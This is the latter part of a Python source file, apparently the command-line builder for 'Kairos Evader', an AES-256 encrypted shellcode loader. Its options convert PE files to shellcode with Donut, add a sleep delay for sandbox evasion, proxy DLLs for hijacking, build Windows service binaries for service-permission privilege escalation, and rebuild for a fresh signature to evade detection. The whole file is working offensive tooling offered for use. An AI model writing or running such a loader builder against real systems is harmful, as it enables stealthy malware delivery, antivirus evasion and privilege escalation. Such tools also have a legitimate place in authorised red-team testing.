        print(f"  [+] Single DLL deployment \u2014 no _orig.dll needed on target!")
    if service:
        print(f"  [+] Service mode: dispatcher registered as \"{service_name}\"")
        print(f"  [+] Falls back to direct execution when not started by the SCM")
    print(f"  [+] Unique binary \u2014 rebuild anytime for a fresh signature")


def banner():
    print("""
Kairos Evader - AES-256 Encrypted Shellcode Loader
Author: Tyler Ramsbey
https://kairos-sec.com
""")


def main():
    banner()
    parser = argparse.ArgumentParser(
        description=f"{TOOL} v{VERSION} by {AUTHOR} \u2014 Hardened AES-256 Encrypted Shellcode Loader Builder"
    )
    parser.add_argument(
        "--payload", "-p",
        required=True,
        help="Path to raw shellcode (payload.bin) or a Windows PE (.exe/.dll/.NET assembly) to convert with Donut"
    )
    parser.add_argument(
        "--delay",
        type=int,
        default=0,
        help="Seconds to sleep before decryption for sandbox evasion (default: 0)"
    )
    parser.add_argument(
        "--donut",
        metavar="PATH",
        default=None,
        help="Path to the Donut generator (default: auto-detect 'donut' in PATH or the donut-shellcode Python module)"
    )
    parser.add_argument(
        "--donut-arch",
        choices=["x64", "x86", "both"],
        default=None,
        help="Architecture for Donut shellcode and the generated loader (default: auto-detect from the PE input, otherwise x64)"
    )
    parser.add_argument(
        "--donut-args",
        metavar="ARGS",
        default="",
        help='Extra arguments passed to Donut, e.g. -c Namespace.Class -m Method -p "arg1 arg2"'
    )
    parser.add_argument(
        "--proxy",
        action="store_true",
        default=False,
        help="Enable DLL proxying \u2014 auto-downloads real DLL and generates runtime forwarding stubs (DLL mode only)"
    )
    console_group = parser.add_mutually_exclusive_group()
    console_group.add_argument(
        "--console",
        dest="console",
        action="store_true",
        default=None,
        help="Build the EXE with a console subsystem so payload output is visible (default: matches the input PE subsystem)"
    )
    console_group.add_argument(
        "--gui",
        dest="console",
        action="store_false",
        help="Build the EXE with a Windows subsystem so it runs without a console window"
    )
    parser.add_argument(
        "--service",
        action="store_true",
        default=False,
        help="Build the EXE as a Windows service binary (SCM dispatcher + status reporting) for service abuse / privilege escalation (EXE mode only)"
    )
    parser.add_argument(
        "--service-name",
        metavar="NAME",
        default="KairosService",
        help="Service name registered with the SCM when using --service \u2014 set it to the target service for unquoted path or weak service permission abuse (default: KairosService)"
    )

    output = parser.add_mutually_exclusive_group(required=True)
    output.add_argument(
        "--dll", "-d",
        metavar="FILENAME",
        help="Build as DLL (e.g. comctl32.dll)"
    )
    output.add_argument(
        "--exe", "-e",
        metavar="FILENAME",
        help="Build as EXE (e.g. updater.exe)"
    )
    argv = sys.argv[1:]
    merged = []
    i = 0
    while i < len(argv):
        if argv[i] == "--donut-args" and i + 1 < len(argv):
            merged.append("--donut-args=" + argv[i + 1])
            i += 2
        else:
            merged.append(argv[i])
            i += 1
    args = parser.parse_args(merged)

    if not os.path.isfile(args.payload):
        print(f"  [!] Payload not found: {args.payload}")
        sys.exit(1)

    if args.proxy and not HAS_PEFILE:
        print("  [!] --proxy requires pefile. Install with: pip install pefile")
        sys.exit(1)

    if args.service and args.dll:
        print("  [!] --service is only supported with --exe")
        sys.exit(1)

    if args.console is True and args.dll:
        print("  [!] --console is only supported with --exe")
        sys.exit(1)

    is_pe = is_pe_payload(args.payload)
    arch = args.donut_arch
    if arch is None:
        arch = "x64"
        if is_pe:
            detected = detect_pe_arch(args.payload)
            if detected:
                arch = detected
                print(f"  [*] Detected payload architecture: {arch}")

    if is_pe:
        backend, _ = find_donut(args.donut)
        if not backend:
            print("  [!] Payload is a Windows PE but Donut was not found")
            print("      Install with: pip install donut-shellcode")
            print("      Or build from source: git clone https://github.com/TheWover/donut && cd donut && make")
            print("      Then pass --donut /path/to/donut")
            sys.exit(1)
    elif args.donut_args:
        print("  [!] --donut-args is only used when the payload is a PE file")

    if is_pe:
        has_params = False
        if args.donut_args:
            try:
                has_params = "params" in parse_donut_args(args.donut_args)
            except ValueError:
                has_params = True  # surfaced again during conversion
        if not has_params and pe_subsystem(args.payload) == 3:
            print("  [*] No payload arguments supplied \u2014 the PE will run with an empty command line")
            print("      Use --donut-args '-p \"...\"' if the payload expects arguments")

    check_tools(arch)

    if args.dll:
        build(args.payload, args.dll, "dll", args.delay, args.proxy,
              donut_bin=args.donut, donut_arch=arch, donut_args=args.donut_args,
              console=args.console)
    else:
        build(args.payload, args.exe, "exe", args.delay, args.proxy, args.service, args.service_name,
              donut_bin=args.donut, donut_arch=arch, donut_args=args.donut_args,
              console=args.console)

    print()


if __name__ == "__main__":
    main()
